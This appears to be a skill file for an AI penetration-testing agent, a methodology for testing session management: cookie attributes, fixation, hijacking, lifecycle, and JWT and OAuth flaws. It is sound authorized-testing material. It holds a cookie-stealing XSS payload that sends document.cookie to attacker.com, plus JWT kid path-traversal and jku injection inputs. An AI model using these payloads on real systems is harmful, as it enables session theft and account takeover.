---
id: "web-session"
name: "Session Security & Management Testing"
version: "1.0.0"
class_id: "session"
category: "web"
tier: "production"
status: "active"
author: "human"
created: "2026-12-03"
updated: "2026-12-04"
references: []
---

# Skill: Session Security & Management Testing

**Purpose:** Identify and exploit session management vulnerabilities in authorized applications. Focus on cookie attributes, session ID entropy, session fixation, session hijacking, CSRF, and session lifecycle flaws.

**Trigger conditions:** Authentication systems, cookie-based sessions, JWT tokens, session management endpoints (login, logout, refresh, password change).

**Required inputs:** Target application, Burp Suite, session analysis tools (Cookie-Editor, sessionid-analyzer), test accounts.

**Preconditions and authorization constraints:** Must have explicit authorization for the engagement scope. Do not hijack real user sessions. Use test accounts. Document entropy analysis without brute-forcing real sessions.

## Research Foundation

This skill integrates research from:
- **HTB Academy** — Module 17: Session Security (Cookie attributes, session fixation, session hijacking, CSRF, JWT, OAuth)
- **PortSwigger** — Session management labs (session fixation, CSRF, JWT)
- **OWASP** — WSTG-SESS, Session Management Cheat Sheet
- **OWASP ASVS** — V3 Session Management
- **CWE-384** (Session Fixation), **CWE-613** (Insufficient Session Expiration), **CWE-352** (CSRF)

---

## Methodology

### Phase 1: Session Mechanism Identification

1. **Identify Session Type:**
   - **Cookie-based:** `Set-Cookie: sessionid=...`
   - **JWT:** `Authorization: Bearer eyJ...` or cookie `token=eyJ...`
   - **SAML:** `SAMLResponse` in POST
   - **OAuth2:** `code`, `access_token`, `refresh_token`
   - **API key:** `X-API-Key`, `Authorization: ApiKey`
   - **Custom headers:** `X-Session-ID`, `X-Auth-Token`

2. **Session Token Analysis:**
   - **Location:** Cookie, header, query param, body
   - **Length:** < 128 bits = weak
   - **Charset:** < 64 chars = weak
   - **Entropy:** Predictable patterns, timestamps, sequential
   - **Encoding:** base64, hex, JWT (base64url)

3. **Session Lifecycle:**
   - **Creation:** Login, registration, OAuth callback
   - **Rotation:** On login, privilege change, logout, password change
   - **Expiration:** Idle timeout, absolute timeout, "remember me"
   - **Invalidation:** Server-side, client-side, both

### Phase 2: Cookie Attribute Testing

1. **Secure Flag:**
   - **Test:** Send cookie over HTTP (not HTTPS)
   - **Vulnerable:** Cookie sent over plaintext → MITM theft
   - **Expected:** `Set-Cookie: session=...; Secure`

2. **HttpOnly Flag:**
   - **Test:** Access cookie via `document.cookie` (XSS)
   - **Vulnerable:** `document.cookie` returns session → XSS theft
   - **Expected:** `Set-Cookie: session=...; HttpOnly`

3. **SameSite Flag:**
   - **Test:** Cross-site POST request (CSRF)
   - **Vulnerable:** Cookie sent on cross-site → CSRF
   - **Expected:** `SameSite=Strict` or `SameSite=Lax`
   - **Note:** Missing = browser default (Chrome: Lax, Firefox: None)

4. **Domain Attribute:**
   - **Test:** Cookie scope to `target.com`
   - **Vulnerable:** `Domain=.target.com` → subdomain leakage
   - **Expected:** Exact host or `__Host-` prefix

5. **Path Attribute:**
   - **Test:** Cookie scope to `/`
   - **Vulnerable:** `Path=/admin` → accessible to other paths? (browser sends to /admin only)
   - **Expected:** Narrow path scope

6. **Expires/Max-Age:**
   - **Test:** Long-lived session
   - **Vulnerable:** No expiration, 1 year, "remember me" indefinitely
   - **Expected:** Short idle timeout (15-30 min), absolute timeout (8-24h)

7. **Cookie Prefixes:**
   - `__Secure-` → Requires `Secure`
   - `__Host-` → Requires `Secure`, `Path=/`, no `Domain`
   - **Test:** Set `__Host-session` with `Domain` → browser rejects (good)

### Phase 3: Session Fixation Testing

1. **Fixation Attack Flow:**
   - **Step 1:** Attacker obtains session ID before login
   - **Step 2:** Attacker sets victim's session ID (URL, cookie, form)
   - **Step 3:** Victim logs in with attacker's session ID
   - **Step 4:** Attacker uses same session ID (now authenticated)

2. **Test Cases:**
   - **Set-cookie before login:** Server sets `sessionid=abc` before auth
   - **Session ID accepted from URL:** `?sessionid=abc`
   - **Session ID accepted from form:** `<input name="sessionid">`
   - **No rotation on login:** Session ID same before/after login
   - **No rotation on privilege change:** User → admin, same session

3. **Confirmation:**
   - Get session ID before login
   - Login with that ID
   - Check if ID changed (good) or same (vulnerable)

### Phase 4: Session Hijacking

1. **XSS → Cookie Theft:**
   - **Payload:** `<script>fetch('https://attacker.com/?c='+document.cookie)</script>`
   - **Requires:** Missing `HttpOnly`
   - **Impact:** Account takeover

2. **MITM → Cookie Interception:**
   - **Requires:** Missing `Secure`, HTTP access
   - **Tool:** `bettercap`, `mitmproxy`, `Wireshark`
   - **Impact:** Session theft on public WiFi

3. **Referer Leakage:**
   - **Test:** Session ID in URL → external link click leaks it
   - **Vulnerable:** `https://target.com/page?sessionid=abc`
   - **Impact:** Session leakage to third parties

4. **Log Leakage:**
   - **Test:** Session ID in access logs, error logs
   - **Vulnerable:** Logs accessible (S3 bucket, debug endpoint)
   - **Impact:** Session theft

5. **Session Prediction:**
   - **Test:** Collect 1000 session IDs, analyze pattern
   - **Tool:** Burp Sequencer
   - **Weak PRNG:** Timestamp-based, sequential
   - **Impact:** Predict future sessions

### Phase 5: Session Lifecycle Testing

1. **Logout:**
   - **Test:** After logout, old session ID still valid?
   - **Vulnerable:** Server doesn't invalidate → replay attack
   - **Expected:** Session invalidated server-side

2. **Password Change:**
   - **Test:** After password change, old sessions valid?
   - **Vulnerable:** Other sessions not invalidated
   - **Expected:** All sessions invalidated (except current)

3. **Idle Timeout:**
   - **Test:** Wait 1 hour, session still valid?
   - **Vulnerable:** No idle timeout
   - **Expected:** 15-30 min idle timeout

4. **Absolute Timeout:**
   - **Test:** Session valid after 24 hours?
   - **Vulnerable:** No absolute timeout
   - **Expected:** 8-24h absolute timeout

5. **Concurrent Sessions:**
   - **Test:** Login from multiple devices
   - **Vulnerable:** Unlimited concurrent sessions
   - **Expected:** Limit or notification

### Phase 6: JWT Session Security

1. **JWT Structure:**
   - Header: `{"alg":"HS256","typ":"JWT"}`
   - Payload: `{"sub":"123","role":"user","exp":1234567890}`
   - Signature: HMAC-SHA256 or RSA

2. **JWT Testing:**
   - **alg:none:** Remove signature, set `alg:none` → accepted?
   - **Algorithm confusion:** RS256 → HS256 (use public key as HMAC secret)
   - **Weak secret:** Hashcat: `hashcat -m 16500 jwt.txt rockyou.txt`
   - **kid injection:** `{"kid":"../../etc/passwd"}` (path traversal)
   - **jku injection:** `{"jku":"https://attacker.com/jwks.json"}`
   - **Signature not verified:** Modify payload, check if accepted

3. **JWT Lifecycle:**
   - **Expiration:** `exp` claim → check if enforced
   - **Refresh token:** Short-lived access + long-lived refresh
   - **Revocation:** Can tokens be revoked? (blacklist, short TTL)
   - **Rotation:** New token on refresh?

### Phase 7: OAuth/SAML Session Analysis

1. **OAuth2 Flow:**
   - **State parameter:** CSRF protection for OAuth
   - **PKCE:** Code verifier/challenge
   - **Redirect URI:** Validated strictly?
   - **Token storage:** Access token in URL? (leakage)

2. **SAML Flow:**
   - **SAMLResponse:** Base64-encoded XML
   - **XML signature:** Validated?
   - **NotOnOrAfter:** Time validation
   - **Audience:** `AudienceRestriction` validated?

---

## Validation Criteria

| Test | Pass Criteria |
|---|---|
| Secure Flag Missing | Cookie sent over HTTP |
| HttpOnly Missing | `document.cookie` returns session |
| SameSite Missing | Cross-site POST succeeds |
| Session Fixation | Same ID before/after login |
| Logout Failure | Old session still valid |
| Password Change | Old sessions still valid |
| Session Prediction | Predictable pattern found |
| JWT alg:none | Token accepted without signature |

---

## False Positive Reduction

| Scenario | Not a Vulnerability |
|---|---|
| Secure flag present | HTTP not accessible |
| HttpOnly present | No XSS potential |
| SameSite=Strict | Cross-site blocked |
| Session rotated on login | Proper implementation |
| Logout invalidates session | Correct behavior |
| Short timeout | Good security |

---

## Attack Chains

| Chain | Initial | Intermediate | Final Impact |
|---|---|---|---|
| XSS → Cookie Theft | No HttpOnly | XSS payload executes | Account takeover |
| Session Fixation → ATO | Predictable ID | Victim logs in | Attacker uses session |
| Logout Failure → Replay | Old session valid | Stolen cookie replayed | Persistent access |
| JWT none → Auth Bypass | alg:none | Impersonate user | Account takeover |
| Referer Leak → Session Theft | Session in URL | Third-party leak | Account takeover |
| Password Change Failure → Persistence | Other sessions valid | Attacker keeps access | Long-term compromise |

---

## Evidence Requirements

- Cookie attribute screenshots (Set-Cookie headers)
- Session ID entropy analysis (Burp Sequencer)
- Session fixation PoC
- Logout/password change test results
- JWT tampering evidence
- Session hijacking demonstrations
- Reproduction steps

---

## Failure Modes

- **Secure + HttpOnly + SameSite=Strict** (proper flags)
- **Session rotation on login** (fixation blocked)
- **Server-side logout** (immediate invalidation)
- **Short idle/absolute timeouts** (hygiene)
- **JWT signature validation** (none rejected)
- **Strong random session IDs** (128+ bit entropy)
- **`__Host-` prefix enforcement**
- **Binding cookies to IP/User-Agent** (limited MITM)

---

## References and Provenance

- **Primary:** HTB Academy — Module 17: Session Security
- **Primary:** OWASP Session Management Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html
- **Secondary:** PortSwigger Session Management — https://portswigger.net/web-security/session-management
- **Reference:** OWASP ASVS V3 Session Management
- **Reference:** WSTG-SESS — https://owasp.org/www-project-testing-guide/v42/4-Web_Application_Security_Testing/06-Session_Management_Testing/
- **Reference:** CWE-384, CWE-613, CWE-352, CWE-614

---

## Related Skills & Capabilities

- `skills/web/csrf/` — CSRF testing
- `skills/web/authn/` — Authentication
- `skills/web/jwt/` — JWT vulnerabilities
- `skills/web/xss/` — XSS (cookie theft)
- `capabilities/auth/session-testing/` — Session testing capability

---

## Tests and Acceptance Criteria

- System can describe session security purpose
- System can analyze cookie attributes
- System can test session fixation, hijacking
- System can analyze JWT session tokens
- System enforces safety constraints (scope, no real session hijack)

## Purpose & Scope

Identify and exploit session management vulnerabilities in authorized applications. Focus on cookie attributes, session ID entropy, session fixation, session hijacking, CSRF, and session lifecycle flaws.

## Trigger Conditions

Authentication systems, cookie-based sessions, JWT tokens, session management endpoints (login, logout, refresh, password change).

## Prerequisites & Inputs

Target application, Burp Suite, session analysis tools (Cookie-Editor, sessionid-analyzer), test accounts.

## Authorization Requirements

Must have explicit authorization for the engagement scope. Do not hijack real user sessions. Use test accounts. Document entropy analysis without brute-forcing real sessions.

## Tool Requirements

Use the tools named in **Methodology**. Record the exact tool, version and invocation in the evidence bundle.

## Evidence Collection

- Cookie attribute screenshots (Set-Cookie headers)
- Session ID entropy analysis (Burp Sequencer)
- Session fixation PoC
- Logout/password change test results
- JWT tampering evidence
- Session hijacking demonstrations
- Reproduction steps

---

## Validation & False-Positive Rejection

| Test | Pass Criteria |
|---|---|
| Secure Flag Missing | Cookie sent over HTTP |
| HttpOnly Missing | `document.cookie` returns session |
| SameSite Missing | Cross-site POST succeeds |
| Session Fixation | Same ID before/after login |
| Logout Failure | Old session still valid |
| Password Change | Old sessions still valid |
| Session Prediction | Predictable pattern found |
| JWT alg:none | Token accepted without signature |

---

| Scenario | Not a Vulnerability |
|---|---|
| Secure flag present | HTTP not accessible |
| HttpOnly present | No XSS potential |
| SameSite=Strict | Cross-site blocked |
| Session rotated on login | Proper implementation |
| Logout invalidates session | Correct behavior |
| Short timeout | Good security |

---

## Output Format

Emit a structured finding: title, class_id, target, endpoint, severity, hypothesis, reproduction steps, evidence ids and impact.

## Failure & Stop Conditions

- **Secure + HttpOnly + SameSite=Strict** (proper flags)
- **Session rotation on login** (fixation blocked)
- **Server-side logout** (immediate invalidation)
- **Short idle/absolute timeouts** (hygiene)
- **JWT signature validation** (none rejected)
- **Strong random session IDs** (128+ bit entropy)
- **`__Host-` prefix enforcement**
- **Binding cookies to IP/User-Agent** (limited MITM)

---

## References & Provenance

- **Primary:** HTB Academy — Module 17: Session Security
- **Primary:** OWASP Session Management Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html
- **Secondary:** PortSwigger Session Management — https://portswigger.net/web-security/session-management
- **Reference:** OWASP ASVS V3 Session Management
- **Reference:** WSTG-SESS — https://owasp.org/www-project-testing-guide/v42/4-Web_Application_Security_Testing/06-Session_Management_Testing/
- **Reference:** CWE-384, CWE-613, CWE-352, CWE-614

---

## Version History

- 1.0.0 (2026-12-04): normalised to the V3 skill contract; content unchanged.
